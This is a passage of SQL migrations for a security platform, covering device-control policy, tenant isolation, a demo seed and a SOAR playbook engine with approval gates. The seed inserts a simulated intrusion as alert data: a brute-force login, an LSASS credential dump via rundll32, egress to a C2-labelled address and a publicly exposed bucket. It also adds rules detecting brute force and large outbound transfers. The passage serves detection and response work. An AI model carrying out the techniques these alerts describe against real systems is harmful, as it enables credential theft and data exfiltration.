create index device_allow_lookup on device_allowlist (tenant_id, vendor_id, product_id, serial);

-- DVC-BR-02: exceptions carry owner, justification and expiry
create table device_exception (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  host_id       uuid references host(id) on delete cascade,
  principal_id  uuid references principal(id) on delete cascade,
  class         device_class not null,
  access        device_access not null default 'read_only',
  justification text not null,
  owner_id      uuid not null references principal(id),
  approved_by   uuid references principal(id),
  expires_on    date not null,
  created_at    timestamptz not null default now(),
  revoked_at    timestamptz
);
create index device_exc_active on device_exception (tenant_id, expires_on)
  where revoked_at is null;

create table device_event (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid not null references host(id) on delete cascade,
  class       device_class not null,
  vendor_id   text, product_id text, serial text,
  action      text not null check (action in ('inserted','blocked','allowed','removed','write')),
  access_granted device_access,
  reason      text,
  user_name   text,
  -- DVC-BR-05: every file written is logged with name, size and hash
  file_name   text, file_size bigint, file_hash text,
  occurred_at timestamptz not null default now()
);
create index device_event_host on device_event (host_id, occurred_at desc);
create index device_event_writes on device_event (tenant_id, occurred_at desc)
  where action = 'write';

/**
 * Resolve device access. Precedence: exception > allowlist > policy.
 * DVC-BR-03: HID is never blocked by a mass-storage rule — a blocked keyboard
 * makes the machine unusable and the control gets removed entirely.
 */
create or replace function device_resolve_access(
  p_tenant uuid, p_host uuid, p_class device_class,
  p_vendor text default null, p_product text default null, p_serial text default null)
returns table (access device_access, matched text, detail text)
language plpgsql stable as $$
declare
  -- NOTE: a `record` variable tests NULL only when EVERY field is null, so
  -- `IF rec IS NOT NULL` silently misses rows that have any null column.
  -- Bind the specific columns and test FOUND instead.
  v_access device_access; v_detail text; v_label text; v_name text;
  v_rules jsonb;
begin
  -- HID is structurally exempt: a blocked keyboard makes the machine unusable
  -- and the whole control gets removed.
  if p_class = 'hid' then
    return query select 'full'::device_access, 'hid_exempt'::text,
      'human interface devices are never blocked'::text;
    return;
  end if;

  select e.access, e.justification into v_access, v_detail
    from device_exception e
   where e.tenant_id = p_tenant and e.class = p_class and e.revoked_at is null
     and e.expires_on >= current_date
     and (e.host_id is null or e.host_id = p_host)
   order by e.expires_on limit 1;
  if found then
    return query select v_access, 'exception'::text, v_detail;
    return;
  end if;

  select a.access, a.label into v_access, v_label
    from device_allowlist a
   where a.tenant_id = p_tenant and a.class = p_class
     and (a.serial is null or a.serial = p_serial)
     and (a.vendor_id is null or a.vendor_id = p_vendor)
     and (a.product_id is null or a.product_id = p_product)
   order by (a.serial is not null) desc, (a.product_id is not null) desc limit 1;
  if found then
    return query select v_access, 'allowlist'::text,
                        coalesce(v_label, 'allow-listed device');
    return;
  end if;

  select p.rules, p.name into v_rules, v_name
    from device_policy p where p.tenant_id = p_tenant and p.is_default limit 1;
  if not found then
    return query select 'block'::device_access, 'default_deny'::text,
      'no policy configured; default deny'::text;
    return;
  end if;

  return query select coalesce((v_rules->>p_class::text)::device_access, 'block'),
                      'policy'::text, v_name;
end $$;

create or replace function device_expire_exceptions(p_tenant uuid)
returns integer language plpgsql as $$
declare n integer;
begin
  update device_exception set revoked_at = now()
   where tenant_id = p_tenant and revoked_at is null and expires_on < current_date;
  get diagnostics n = row_count;
  return n;
end $$;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['xdr_signal','xdr_entity','xdr_incident','xdr_correlation_config',
                     'device_policy','device_allowlist','device_exception','device_event'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

do $$
declare i int;
  child text[][] := array[
    array['xdr_incident_entity','xdr_incident','incident_id'],
    array['xdr_incident_note','xdr_incident','incident_id']
  ];
begin
  for i in 1 .. array_length(child,1) loop
    execute format('alter table %I enable row level security', child[i][1]);
    execute format('drop policy if exists tenant_isolation on %I', child[i][1]);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or exists (
        select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))
      with check (is_service_role() or exists (
        select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))$f$,
      child[i][1], child[i][2], child[i][1], child[i][3],
      child[i][2], child[i][1], child[i][3]);
  end loop;
end $$;

create or replace view v_xdr_incident as
select i.*, p.display_name as assigned_name,
       (select count(*) from xdr_signal s where s.incident_id = i.id) as members,
       extract(epoch from (i.last_seen - i.first_seen))::int as span_seconds
  from xdr_incident i
  left join principal p on p.id = i.assigned_to;

-- ==========================================================================
-- SIGNAL EMI
```


## `20260729001300_phase3_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 1300 PHASE 3 SEED
-- Permissions, parsers, sources, correlation rules, a cross-domain attack
-- chain, and device-control policy.
-- ============================================================================
set search_path = citadel, public;

-- ------------------------------------------------------------ permissions --
insert into permission (key, category, description, risk) values
 ('siem.search','siem','Run searches over ingested data','normal'),
 ('siem.source.write','siem','Onboard or modify log sources','sensitive'),
 ('siem.parser.write','siem','Create or edit parsers','sensitive'),
 ('siem.rule.write','siem','Create or edit correlation rules','sensitive'),
 ('siem.retention.write','siem','Change retention configuration','critical'),
 ('siem.legalhold','siem','Apply or release a legal hold','critical'),
 ('siem.export','siem','Export search results','sensitive'),
 ('xdr.view','detection','View incidents and attack chains','normal'),
 ('xdr.triage','detection','Assign, comment and change incident state','normal'),
 ('xdr.close','detection','Close an incident with a disposition','normal'),
 ('xdr.respond.crossdomain','detection','Execute a cross-domain containment','critical'),
 ('xdr.correlation.write','detection','Modify correlation rules','sensitive'),
 ('devctl.view','endpoint','View device control policy and activity','normal'),
 ('devctl.policy.write','endpoint','Modify device control policy','sensitive'),
 ('devctl.allowlist','endpoint','Add a device to the allow-list','sensitive'),
 ('devctl.exception','endpoint','Grant a temporary device exception','sensitive')
on conflict (key) do nothing;

-- --------------------------------------------------------- builtin parsers --
insert into log_parser (tenant_id, name, kind, rules, field_map, builtin, samples) values
 (null,'syslog-rfc5424','syslog',
  '[{"type":"regex","pattern":"^<(\\d+)>\\d+ (\\S+) (\\S+) (\\S+) (\\S+) (\\S+) (.*)$","groups":["pri","ts","host","app","procid","msgid","msg"]},{"type":"kv"}]',
  '{"host_name":"host","process_name":"app","severity":"pri"}', true,
  '["<134>1 2026-07-29T09:00:00Z fw01 sshd 1234 - user=admin src_ip=10.0.0.5 outcome=failure"]'),
 (null,'cef','cef',
  '[{"type":"regex","pattern":"^CEF:\\d\\|([^|]*)\\|([^|]*)\\|([^|]*)\\|([^|]*)\\|([^|]*)\\|(\\d+)\\|(.*)$","groups":["vendor","product","version","sig","name","sev","ext"]},{"type":"kv"}]',
  '{"event_action":"name","severity":"sev","src_ip":"src","dst_ip":"dst","src_user":"suser"}', true,
  '["CEF:0|Acme|FW|1.0|100|Blocked connection|7|src=10.0.0.5 dst=185.220.101.44 spt=443"]'),
 (null,'json-generic','json',
  '[{"type":"json"}]',
  '{"event_category":"category","event_action":"action","event_outcome":"outcome","src_ip":"src_ip","src_user":"user","host_name":"host"}',
  true, '["{\"category\":\"authentication\",\"action\":\"logon\",\"outcome\":\"failure\",\"user\":\"priya\",\"src_ip\":\"89.64.12.7\"}"]'),
 (null,'winevent','winevent',
  '[{"type":"kv"}]',
  '{"event_action":"EventID","src_user":"TargetUserName","host_name":"Computer","src_ip":"IpAddress","event_outcome":"Status"}',
  true, '["EventID=4625 TargetUserName=administrator Computer=SRV-APP-03 IpAddress=89.64.12.7 Status=failure"]')
on conflict do nothing;

-- ============================================================================
-- DEMO WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; p_ravi uuid; p_priya uuid;
  h1 uuid; h3 uuid; h4 uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid; ar_audit uuid;
  ps_win uuid; ps_json uuid; ps_cef uuid;
  src_win uuid; src_fw uuid; src_app uuid;
  cr_brute uuid; cr_exfil uuid;
  dp_std uuid;
  s1 uuid; s2 uuid; s3 uuid; s4 uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into p_ravi from principal where upn='ravi.menon@acme.co.in';
  select id into p_priya from principal where upn='priya.nair@acme.co.in';
  select id into h1 from host where hostname='SRV-APP-01';
  select id into h3 from host where hostname='SRV-APP-03';
  select id into h4 from host where hostname='LNX-CAD-01';
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';
  select id into ar_audit from admin_role where tenant_id=t_acme and name='Auditor';
  select id into ps_win  from log_parser where name='winevent';
  select id into ps_json from log_parser where name='json-generic';
  select id into ps_cef  from log_parser where name='cef';

  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission
     where key like 'siem.%' or key like 'xdr.%' or key like 'devctl.%'
    on conflict do nothing;

  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'siem.search','allow'),(ar_sec,'siem.source.write','allow'),
    (ar_sec,'siem.parser.write','allow'),(ar_sec,'siem.rule.write','allow'),
    (ar_sec,'siem.export','allow'),
    (ar_sec,'siem.retention.write','deny'),(ar_sec,'siem.legalhold','deny'),
    (ar_sec,'xdr.view','allow'),(ar_sec,'xdr.triage','allow'),
    (ar_sec,'xdr.close','allow'),(ar_sec,'xdr.correlation.write','allow'),
    (ar_sec,'xdr.respond.crossdomain','deny'),
    (ar_sec,'devctl.view','allow'),(ar_sec,'devctl.policy.write','allow'),
    (ar_sec,'devctl.allowlist','allow'),(ar_sec,'devctl.exception','allow'),
    (ar_l1,'siem.search','allow'),(ar_l1,'xdr.view','allow'),
    (ar_l1,'devctl.view','allow'),
    (ar_audit,'siem.search','allow'),(ar_audit,'siem.export','allow'),
    (ar_audit,'xdr.view','allow')
    on conflict do nothing;

  -- ---------------------------------------------------------- log sources --
  insert into log_source (tenant_id,name,kind,credential_ref,parser_id,rate_limit_eps,created_by)
   values (t_acme,'Windows Security Events','winevent','vault://acme/siem/winevent',ps_win,50000,p_ravi)
   returning id into src_win;
  insert into log_source (tenant_id,name,kind,credential_ref,parser_id,rate_limit_eps,created_by)
   values (t_acme,'Perimeter Firewall','cef','vault://acme/siem/fw',ps_cef,100000,p_ravi)
   returning id into src_fw;
  insert into log_source (tenant_id,name,kind,credential_ref,parser_id,created_by)
   values (t_acme,'Application Audit','json','vault://acme/siem/app',ps_json,p_ravi)
   returning id into src_app;

  insert into siem_retention (tenant_id,source_id,hot_days,warm_days,cold_days,archive_target)
   values (t_acme,src_win,90,275,2555,'s3://citadel-archive/acme/winevent'),
          (t_acme,src_fw,30,90,365,'s3://citadel-archive/acme/fw'),
          (t_acme,src_app,90,275,2555,null);

  -- ------------------------------------------------------ ingest real logs --
  perform siem_ensure_partition(current_date);

  -- brute force burst from a known-hostile address
  perform siem_ingest(t_acme, src_win, (
    select jsonb_agg(jsonb_build_object(
      'raw', format('EventID=4625 TargetUserName=administrator Computer=SRV-APP-03 IpAddress=89.64.12.7 Status=failure Attempt=%s', g),
      'ts', (now() - ((12 - g) || ' minutes')::interval)::text))
    from generate_series(1,12) g));

  -- the successful logon that follows
  perform siem_ingest(t_acme, src_win, jsonb_build_array(
    jsonb_build_object('raw',
      'EventID=4624 TargetUserName=administrator Computer=SRV-APP-03 IpAddress=89.64.12.7 Status=success',
      'ts', (now() - interval '9 minutes')::text)));

  -- firewall egress to the same infrastructure
  perform siem_ingest(t_acme, src_fw, jsonb_build_array(
    jsonb_build_object('raw',
      'CEF:0|Acme|FW|1.0|100|Allowed connection|5|src=10.20.4.31 dst=185.220.101.44 spt=49221 dpt=443 out=412000000',
      'ts', (now() - interval '5 minutes')::text),
    jsonb_build_object('raw',
      'CEF:0|Acme|FW|1.0|100|Blocked connection|7|src=10.20.4.31 dst=193.32.162.10 spt=49222 dpt=8080',
      'ts', (now() - interval '4 minutes')::text)));

  -- an unparseable line, so the dead-letter path has real content
  perform siem_ingest(t_acme, src_app, jsonb_build_array(
    jsonb_build_object('raw','<<< corrupted frame 0x00 not json >>>')));

  -- ------------------------------------------------------ correlation rules --
  insert into siem_correlation_rule
    (tenant_id,name,description,severity,condition,group_by,threshold,window_minutes,mitre,enabled,created_by)
   values (t_acme,'Windows brute force',
     'Ten or more failed logons from one source address within fifteen minutes',
     'high',
     '{"all":[{"field":"event_action","op":"eq","value":"4625"}]}'::jsonb,
     'src_ip', 10, 15, '{T1110}', true, p_ravi)
   returning id into cr_brute;

  insert into siem_correlation_rule
    (tenant_id,name,description,severity,condition,group_by,threshold,window_minutes,mitre,enabled,created_by)
   values (t_acme,'Large outbound transfer',
     'Egress volume above 100 MB in a single connection',
     'medium',
     '{"all":[{"field":"event_action","op":"contains","value":"Allowed"}]}'::jsonb,
     'src_ip', 1, 60, '{T1567}', true, p_ravi)
   returning id into cr_exfil;

  perform siem_evaluate_all(t_acme);

  -- ==========================================================================
  -- A CROSS-DOMAIN ATTACK CHAIN
  -- identity → endpoint → network → cloud, all sharing entities, so the
  -- correlator has something real to stitch together.
  -- ==========================================================================
  insert into xdr_correlation_config (tenant_id, window_hours, min_signals)
   values (t_acme, 168, 2) on conflict (tenant_id) do nothing;

  insert into xdr_signal (tenant_id,domain,source_table,severity,title,occurred_at,entities,mitre,detail)
   values (t_acme,'identity','siem_alert','high',
     'Brute force succeeded against administrator', now()-interval '9 minutes',
     '[{"kind":"user","value":"administrator","role":"target"},
       {"kind":"ip","value":"89.64.12.7","role":"actor"},
       {"kind":"host","value":"SRV-APP-03","role":"target"}]'::jsonb,
     '{T1110}', '{"failed_attempts":12,"succeeded_at":"T-9m"}'::jsonb)
   returning id into s1;

  insert into xdr_signal (tenant_id,domain,source_table,severity,title,occurred_at,entities,mitre,detail)
   values (t_acme,'endpoint','edr_detection','critical',
     'LSASS credential dump via comsvcs', now()-interval '7 minutes',
     '[{"kind":"host","value":"SRV-APP-03","role":"target"},
       {"kind":"user","value":"administrator","role":"actor"},
       {"kind":"process","value":"rundll32.exe","role":"actor"}]'::jsonb,
     '{T1003.001}', '{"parent":"winword.exe","pid":7712}'::jsonb)
   returning id into s2;

  insert into xdr_signal (tenant_id,domain,source_table,severity,title,occurred_at,entities,mitre,detail)
   values (t_acme,'network','siem_event','high',
     '412 MB egress to known C2 infrastructure', now()-interval '5 minutes',
     '[{"kind":"host","value":"SRV-APP-03","role":"actor"},
       {"kind":"ip","value":"185.220.101.44","role":"infrastructure"}]'::jsonb,
     '{T1567}', '{"bytes_out":412000000,"reputation":100}'::jsonb)
   returning id into s3;

  insert into xdr_signal (tenant_id,domain,source_table,severity,title,occurred_at,entities,mitre,detail)
   values (t_acme,'cloud','cloud_finding','medium',
     'Storage bucket policy changed to public', now()-interval '3 minutes',
     '[{"kind":"user","value":"administrator","role":"actor"},
       {"kind":"account","value":"acme-prod-s3","role":"target"}]'::jsonb,
     '{T1530}', '{"bucket":"acme-prod-backups"}'::jsonb)
   returning id into s4;

  -- an unrelated signal that must NOT be pulled into the incident
  insert into xdr_signal (tenant_id,domain,source_table,severity,title,occurred_at,entities,mitre)
   values (t_acme,'endpoint','av_verdict','low',
     'PUP quarantined on a build machine', now()-interval '2 hours',
     '[{"kind":"host","value":"MAC-BUILD-01","role":"target"}]'::jsonb, '{}');

  perform xdr_correlate(t_acme);

  -- ------------------------------------------------------- device control --
  insert into device_policy (tenant_id,name,is_default,require_encryption,created_by)
   values (t_acme,'Standard Device Policy',true,true,p_ravi)
   returning id into dp_std;

  insert into device_allowlist (tenant_id,vendor_id,product_id,serial,class,access,label,added_by)
   values (t_acme,'0x0951','0x1666','4C530001120523107455','mass_storage','read_only',
           'Kingston DataTraveler — Finance approved',p_ravi),
          (t_acme,'0x1058',null,null,'mass_storage','read_only',
           'Western Digital encrypted drives',p_ravi);

  insert into device_exception (tenant_id,host_id,class,access,justification,owner_id,
                                approved_by,expires_on)
   values (t_acme,h4,'mass_storage','full',
     'CAD deliverables to client on physical media — CHG-5510',p_ravi,p_ravi,
     current_date + 14),
   -- one already lapsed, for the sweep
          (t_acme,h1,'optical','full',
     'One-off software install from disc',p_ravi,p_ravi, current_date - 2);

  insert into device_event (tenant_id,host_id,class,vendor_id,product_id,serial,
                            action,access_granted,reason,user_name,occurred_at)
   values (t_acme,h3,'mass_storage','0x0781','0x5583','AA010203','blocked',null,
           'not allow-listed; policy default deny','ACME\priya',now()-interval '3 hours'),
          (t_acme,h4,'mass_storage','0x0951','0x1666','4C530001120523107455','allowed',
           'full','host exception CHG-5510','deploy',now()-interval '1 hour');

  insert into device_event (tenant_id,host_id,class,action,file_name,file_size,file_hash,
                            user_name,occurred_at)
   values (t_acme,h4,'mass_storage','write','client-deliverable.zip',284117000,
           '9d1c4f8a2b3e5d7c1a0f6e8b4d2c9a7f3e5b1d8c6a4f2e0b9d7c5a3f1e8b6d4c',
           'deploy',now()-interval '55 minutes');
end $$;

```


## `20260729001400_soar.sql`

```sql
-- ============================================================================
-- CITADEL — 1400 SOAR (Security Orchestration, Automation and Response)
--
-- SOAR exists because the first ten minutes of every incident are the same ten
-- minutes, done by hand, badly, at 3am. Automating them is only acceptable if
-- automation carries the same accountability as a human — hence versioning,
-- dry-run and mandatory approval on destructive work.
--
-- Design commitments:
--   SOR-BR-01  a destructive, irreversible step requires human approval, always
--   SOR-BR-02  playbooks are versioned; a running execution stays on its version
--   SOR-BR-03  every playbook is executable in dry-run with no side effects
--   SOR-BR-04  automated actions are audited with the playbook as actor
--   SOR-BR-05  a mid-execution failure leaves a documented state
--   SOR-BR-06  loops and external calls carry hard timeouts and iteration caps
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type playbook_state  as enum ('draft','testing','enabled','disabled','archived');
  create type execution_state as enum
    ('queued','running','waiting_approval','succeeded','failed','halted','cancelled');
  create type step_state      as enum
    ('pending','running','succeeded','failed','skipped','awaiting_approval','timed_out');
  create type trigger_kind    as enum ('manual','incident','detection','schedule','webhook');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- ACTION LIBRARY
-- The set of things a playbook may do. `destructive` and `reversible` are
-- declared here, not decided at runtime, so validation can be static.
-- ==========================================================================
create table soar_action (
  key            text primary key,
  category       text not null
                 check (category in ('endpoint','identity','network','cloud',
                                     'ticketing','notify','enrich','control')),
  description    text not null,
  -- SOR-BR-01 inputs: static properties drive save-time validation
  destructive    boolean not null default false,
  reversible     boolean not null default true,
  requires_permission text references permission(key),
  input_schema   jsonb not null default '{}',
  timeout_seconds integer not null default 60 check (timeout_seconds between 1 and 3600),
  builtin        boolean not null default true,
  tenant_id      uuid references tenant(id) on delete cascade,
  -- SOR-FR-10: custom actions carry a sandbox reference, never inline code
  sandbox_ref    text,
  created_by     uuid references principal(id),
  created_at     timestamptz not null default now()
);
create index soar_action_cat on soar_action (category);

-- ==========================================================================
-- PLAYBOOKS AND VERSIONS
-- SOR-BR-02: the playbook row is a pointer; the definition lives in versions.
-- ==========================================================================
create table soar_playbook (
  id             uuid primary key default gen_random_uuid(),
  tenant_id      uuid not null references tenant(id) on delete cascade,
  name           text not null,
  description    text,
  state          playbook_state not null default 'draft',
  trigger_on     trigger_kind not null default 'manual',
  trigger_filter jsonb not null default '{}',
  current_version integer not null default 0,
  -- SOR-BR-06: caps live on the playbook so no execution can be unbounded
  max_runtime_seconds integer not null default 900
                 check (max_runtime_seconds between 10 and 86400),
  max_iterations integer not null default 25 check (max_iterations between 1 and 1000),
  enabled_by     uuid references principal(id),
  enabled_at     timestamptz,
  created_by     uuid references principal(id),
  created_at     timestamptz not null default now(),
  updated_at     timestamptz not null default now(),
  unique (tenant_id, name)
);
create index soar_playbook_trigger on soar_playbook (tenant_id, trigger_on)
  where state = 'enabled';

create table soar_playbook_version (
  playbook_id  uuid not null references soar_playbook(id) on delete cascade,
  version      integer not null,
  definition   jsonb not null,
  notes        text,
  published_by uuid references principal(id),
  published_at timestamptz not null default now(),
  primary key (playbook_id, version)
);

-- ==========================================================================
-- EXECUTIONS
-- ==========================================================================
create table soar_execution (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  playbook_id  uuid not null references soar_playbook(id) on delete cascade,
  -- SOR-BR-02: the version is copied at launch and never re-read
  version      integer not null,
  state        execution_state not null default 'queued',
  dry_run      boolean not null default false,
  trigger_on   trigger_kind not null default 'manual',
  trigger_ref  uuid,
  triggered_by uuid references principal(id),
  context      jsonb not null default '{}',
  -- SOR-BR-03: the full planned action list, dry-run or not
  planned      jsonb not null default '[]',
  steps_total  integer not null default 0,
  steps_done   integer not null default 0,
  iterations   integer not null default 0,
  started_at   timestamptz not null default now(),
  finished_at  timestamptz,
  duration_ms  integer,
  -- SOR-BR-05: a failure records where it stopped and what to do about it
  error        text,
  halt_reason  text,
  remediation  text,
  foreign key (playbook_id, version)
    references soar_playbook_version (playbook_id, version)
);
create index soar_exec_playbook on soar_execution (playbook_id, started_at desc);
create index soar_exec_state on soar_execution (tenant_id, state)
  where state in ('running','waiting_approval','queued');

create table soar_step_run (
  id           bigserial primary key,
  execution_id uuid not null references soar_execution(id) on delete cascade,
  tenant_id    uuid not null references tenant(id) on delete cascade,
  step_index   integer not null,
  step_id      text not null,
  action_key   text not null,
  state        step_state not null default 'pending',
  iteration    integer not null default 0,
  input        jsonb not null default '{}',
  output       jsonb not null default '{}',
  error        text,
  started_at   timestamptz,
  finished_at  timestamptz,
  duration_ms  integer
);
create index soar_step_exec on soar_step_run (execution_id, step_index, iteration);

-- ==========================================================================
-- APPROVAL GATES
-- Separation of duties applies to automation exactly as it does to people.
-- ==========================================================================
create table soar_approval (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  execution_id uuid not null references soar_execution(id) on delete cascade,
  step_run_id  bigint references soar_step_run(id) on delete cascade,
  step_id      text not null,
  action_key   text not null,
  prompt       text not null,
  requested_by uuid references principal(id),
  requested_at timestamptz not null default now(),
  expires_at   timestamptz not null,
  state        text not null default 'pending'
               check (state in ('pending','approved','rejected','expired')),
  decided_by   uuid references principal(id),
  decided_at   timestamptz,
  note         text,
  -- SOR-E-002: expiry escalates; it never auto-approves
  escalate_to  uuid references principal(id),
  escalated_at timestamptz,
  constraint approval_no_self
    check (decided_by is null or requested_by is null or decided_by <> requested_by)
);
create index soar_approval_pending on soar_approval (tenant_id, expires_at)
  where state = 'pending';

-- ==========================================================================
-- VALIDATION — SOR-AC-01: a destructive step without approval fails at SAVE
-- time, not at run time. Runtime rejection is too late; the playbook is
-- already enabled and the operator already believes it is safe.
-- ==========================================================================
create or replace function soar_validate(p_tenant uuid, p_definition jsonb)
returns table (out_ok boolean, out_errors jsonb)
language plpgsql stable as $$
declare
  v_errors jsonb := '[]'::jsonb;
  v_ids    text[] := '{}';
  v_step   jsonb;
  v_idx    integer := 0;
  v_key    text;
  v_destructive boolean;
  v_reversible  boolean;
  v_found  boolean;
begin
  if jsonb_typeof(p_definition) <> 'array' then
    return query select false,
      jsonb_build_array(jsonb_build_object(
        'code','VALIDATION_FAILED','step',null,
        'message','definition must be an array of steps'));
    return;
  end if;

  if jsonb_array_length(p_definition) = 0 then
    v_errors := v_errors || jsonb_build_object(
      'code','VALIDATION_FAILED','step',null,
      'message','a playbook must contain at least one step');
  end if;

  for v_step in select * from jsonb_array_elements(p_definition) loop
    v_idx := v_idx + 1;
    v_key := v_step->>'action';

    if v_step->>'id' is null then
      v_errors := v_errors || jsonb_build_object(
        'code','VALIDATION_FAILED','step',v_idx,
        'message','every step requires an id');
    elsif (v_step->>'id') = any(v_ids) then
      v_errors := v_errors || jsonb_build_object(
        'code','VALIDATION_FAILED','step',v_step->>'id',
        'message','duplicate step id');
    else
      v_ids := v_ids || (v_step->>'id');
    end if;

    if v_key is null then
      v_errors := v_errors || jsonb_build_object(
        'code','VALIDATION_FAILED','step',coalesce(v_step->>'id', v_idx::text),
        'message','every step requires an action');
      continue;
    end if;

    select a.destructive, a.reversible into v_destructive, v_reversible
      from soar_action a
     where a.key = v_key and (a.builtin or a.tenant_id = p_tenant);
    v_found := found;

    if not v_found then
      v_errors := v_errors || jsonb_build_object(
        'code','ACTION_UNAVAILABLE','step',v_step->>'id',
        'message', format('unknown action %s', v_key));
      continue;
    end if;

    -- SOR-BR-01
    if v_destructive and not v_reversible
       and coalesce((v_step->'approval'->>'required')::boolean, false) = false then
      v_errors := v_errors || jsonb_build_object(
        'code','VALIDATION_FAILED','step',v_step->>'id',
        'message', format(
          'action %s is destructive and irreversible; approval.required must be true',
          v_key));
    end if;

    -- SOR-BR-06
    if v_step ? 'loop' then
      if (v_step->'loop'->>'max') is null then
        v_errors := v_errors || jsonb_build_object(
          'code','LOOP_CAP_EXCEEDED','step',v_step->>'id',
          'message','a loop step must declare loop.max');
      elsif (v_step->'loop'->>'max')::int > 1000 then
        v_errors := v_errors || jsonb_build_object(
          'code','LOOP_CAP_EXCEEDED','step',v_step->>'id',
          'message','loop.max may not exceed 1000');
      end if;
    end if;

    if coalesce((v_step->'approval'->>'required')::boolean, false)
       and coalesce((v_step->'approval'->>'timeout_minutes')::int, 0) <= 0 then
      v_errors := v_errors || jsonb_build_object(
        'code','VALIDATION_FAILED','step',v_step->>'id',
        'message','an approval step requires approval.timeout_minutes > 0');
    end if;
  end loop;

  return query select jsonb_array_length(v_errors) = 0, v_errors;
end $$;

/**
 * Publish a new version. Returns the version number. The playbook row's
 * current_version moves; running executions do not — they hold their own
 * version column and the FK guarantees the definition survives.
 */
create or replace function soar_publish(
  p_playbook uuid, p_definition jsonb, p_notes text, p_by uuid)
returns integer language plpgsql as $$
declare v_next integer; v_tenant uuid; v_ok boolean; v_err jsonb;
begin
  select tenant_id, current_version + 1 into v_tenant, v_next
    from soar_playbook where id = p_playbook;
  if not found then raise exception 'playbook not found' using errcode = 'no_data_found'; end if;

  select out_ok, out_errors into v_ok, v_err from soar_validate(v_tenant, p_definition);
  if not v_ok then
    raise exception 'playbook validation failed: %', v_err::text
      using errcode = 'check_violation';
  end if;

  insert into soar_playbook_version (playbook_id, version, definition, notes, published_by)
  values (p_playbook, v_next, p_definition, p_notes, p_by);

  update soar_playbook
     set current_version = v_next, updated_at = now(),
         -- an edit to an enabled playbook drops it back to testing: the new
         -- version has not been dry-run and must not fire on live incidents
         state = case when state = 'enabled' then 'testing' else state end
   where id = p_playbook;
  return v_next;
end $$;

/** Expire approvals that were never actioned. SOR-E-002: escalate, never grant. */
create or replace function soar_expire_approvals(p_tenant uuid)
returns table (out_expired integer, out_escalated integer)
language plpgsql as $$
declare v_exp integer := 0; v_esc integer := 0;
begin
  with e as (
    update soar_approval
       set state = 'expired',
           escalated_at = case when escalate_to is not null then now() else null end
     where tenant_id = p_tenant and state = 'pending' and expires_at < now()
     returning id, execution_id, escalate_to)
  select count(*)::int, count(escalate_to)::int into v_exp, v_esc from e;

  -- the execution halts in a documented state; it does not proceed
  update soar_execution
     set state = 'halted', finished_at = now(),
         halt_reason = 'approval expired',
         remediation = 'Re-run the playbook after obtaining approval, '
                       || 'or complete the remaining steps manually.'
   where tenant_id = p_tenant and state = 'waiting_approval'
     and id in (select execution_id from soar_approval
                 where tenant_id = p_tenant and state = 'expired');

  return query select v_exp, v_esc;
end $$;

/** Automation coverage and time saved — the numbers that justify the module. */
create or replace function soar_metrics(p_tenant uuid, p_days integer default 30)
returns table (executions bigint, succeeded bigint, failed bigint, halted bigint,
               dry_runs bigint, success_rate numeric, avg_duration_ms numeric,
               manual_minutes_saved numeric, approvals_pending bigint,
               approval_latency_p50_seconds numeric)
language sql stable as $$
  with x as (
    select * from soar_execution
     where tenant_id = p_tenant and started_at > now() - (p_days || ' days')::interval),
  live as (select * from x where not dry_run)
  select (select count(*) from x),
         (select count(*) from live where state = 'succeeded'),
         (select count(*) from live where state = 'failed'),
         (select count(*) from live where state = 'halted'),
         (select count(*) from x where dry_run),
         case when (select count(*) from live) = 0 then null
              else round(100.0 * (select count(*) from live where state='succeeded')
                         / (select count(*) from live), 2) end,
         (select round(avg(duration_ms), 1) from live where duration_ms is not null),
         -- each automated step replaces a conservative two minutes of console work
         (select coalesce(sum(steps_done), 0) * 2.0 from live where state = 'succeeded'),
         (select count(*) from soar_approval
           where tenant_id = p_tenant and state = 'pending'),
         (select round(percentile_cont(0.5) within group (
                   order by extract(epoch from (decided_at - requested_at)))::numeric, 1)
            from soar_approval
           where tenant_id = p_tenant and decided_at is not null)
$$;

create or replace view v_soar_playbook as
select p.*,
       (select count(*) from soar_playbook_version v where v.playbook_id = p.id) as versions,
       (select count(*) from soar_execution e
         where e.playbook_id = p.id and not e.dry_run) as executions,
       (select count(*) from soar_execution e
         where e.playbook_id = p.id and e.state = 'succeeded' and not e.dry_run) as successes,
       (select max(started_at) from soar_execution e where e.playbook_id = p.id) as last_run_at,
       (select count(*) from jsonb_array_elements(v.definition)) as steps
  from soar_playbook p
  left join soar_playbook_version v
    on v.playbook_id = p.id and v.version = p.current_version;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['soar_playbook','soar_execution','soar_step_run','soar_approval'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

alter table soar_playbook_version enable row level security;
drop policy if exists tenant_isolation on soar_playbook_version;
create policy tenant_isolation on soar_playbook_version
  using (is_service_role() or exists (
    select 1 from soar_playbook p
